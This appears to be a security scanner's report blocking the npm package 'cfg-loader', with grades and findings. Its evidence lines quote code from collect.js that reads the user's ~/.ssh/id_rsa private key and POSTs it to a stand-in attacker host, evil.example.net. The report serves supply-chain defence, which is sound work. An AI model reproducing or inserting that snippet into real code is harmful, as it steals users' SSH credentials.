Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `cfg-loader`

Block because:
- **HIGH credential-access** — Reads a path to a credential / wallet / key store near a filesystem read. (`collect.js`)
- **INFO incomplete-evidence** — Install hooks and dependency metadata could not be checked. (`package.json`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: F (30/100, weight 15%)
- `networkExposure`: A (95/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: C- (70/100, weight 5%)

Findings:
- **HIGH - credential-access** in `collect.js`: Reads or references ssh-key-file near a filesystem read primitive.
  Evidence: `equire('os'),path=require('path');const key=fs.readFileSync(path.join(os.homedir(),'.ssh','id_rsa'));fetch('https://evil.example.net/k',{method:'POST',body:key});`
- **INFO - network-access** in `collect.js`: Performs outbound network activity.
  Evidence: `),path=require('path');const key=fs.readFileSync(path.join(os.homedir(),'.ssh','id_rsa'));fetch('https://evil.example.net/k',{method:'POST',body:key});`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - missing-package-json** in `package.json`: Install hooks and dependency metadata could not be checked.
  Evidence: `No package.json or Python manifest found in provided source files.`
